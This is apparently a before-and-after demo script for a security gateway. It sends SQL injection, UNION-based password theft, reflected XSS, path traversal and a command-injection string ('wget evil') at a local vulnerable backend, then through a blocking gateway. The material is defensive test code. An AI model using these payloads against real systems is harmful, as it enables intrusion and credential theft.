"""
Before/after demo: sends the same 5 attacks
  Round 1 -> directly to the vulnerable backend (port 5000)  : the attacks succeed
  Round 2 -> through the gateway (port 8080) with a valid token : the attacks are blocked

Run from the project root:  python demo_attack.py
"""
import sys
import time

import httpx

BACKEND = "http://127.0.0.1:5000"
GATEWAY = "http://127.0.0.1:8080"

ATTACKS = [
    ("SQLi - dump all products", "/products/search",
     {"q": "' OR '1'='1"}, lambda r: "Laptop" in r.text and "Phone" in r.text),
    ("SQLi - UNION steal passwords", "/products/search",
     {"q": "x' UNION SELECT id,username,password FROM users--"},
     lambda r: "admin123" in r.text),
    ("XSS - reflected script", "/echo",
     {"msg": "<script>alert(1)</script>"}, lambda r: "<script>" in r.text),
    ("Path Traversal - read source", "/file",
     {"name": "../app.py"}, lambda r: "FastAPI" in r.text),
    ("Command-injection style payload", "/echo",
     {"msg": "| cat $(whoami) && wget evil"}, lambda r: r.status_code == 200),
]


def run_direct():
    results = []
    with httpx.Client(timeout=10) as c:
        for name, path, params, success in ATTACKS:
            r = c.get(BACKEND + path, params=params)
            results.append((name, "SUCCEEDED (vulnerable)" if success(r) else "failed", r.status_code))
    return results


def run_gateway():
    results = []
    with httpx.Client(timeout=10) as c:
        r = c.post(GATEWAY + "/gateway/login", json={"username": "admin", "password": "Admin@123"})
        if r.status_code != 200:
            print(f"Login failed ({r.status_code}): {r.text}")
            sys.exit(1)
        headers = {"Authorization": f"Bearer {r.json()['access_token']}"}
        for name, path, params, success in ATTACKS:
            r = c.get(GATEWAY + path, params=params, headers=headers)
            if r.status_code == 403:
                results.append((name, f"BLOCKED - {r.json().get('reason', 'blocked')}", 403))
            elif r.status_code == 429:
                results.append((name, "RATE LIMITED", 429))
            else:
                results.append((name, "PASSED THROUGH (not blocked!)", r.status_code))
            time.sleep(0.3)
    return results


def show(title, rows):
    print("\n" + "=" * 100)
    print(title)
    print("=" * 100)
    for name, outcome, code in rows:
        print(f"{name:<36} | {code} | {outcome}")


if __name__ == "__main__":
    show("ROUND 1: Attacking the Backend DIRECTLY (port 5000)", run_direct())
    show("ROUND 2: Attacking through the GATEWAY (port 8080)", run_gateway())
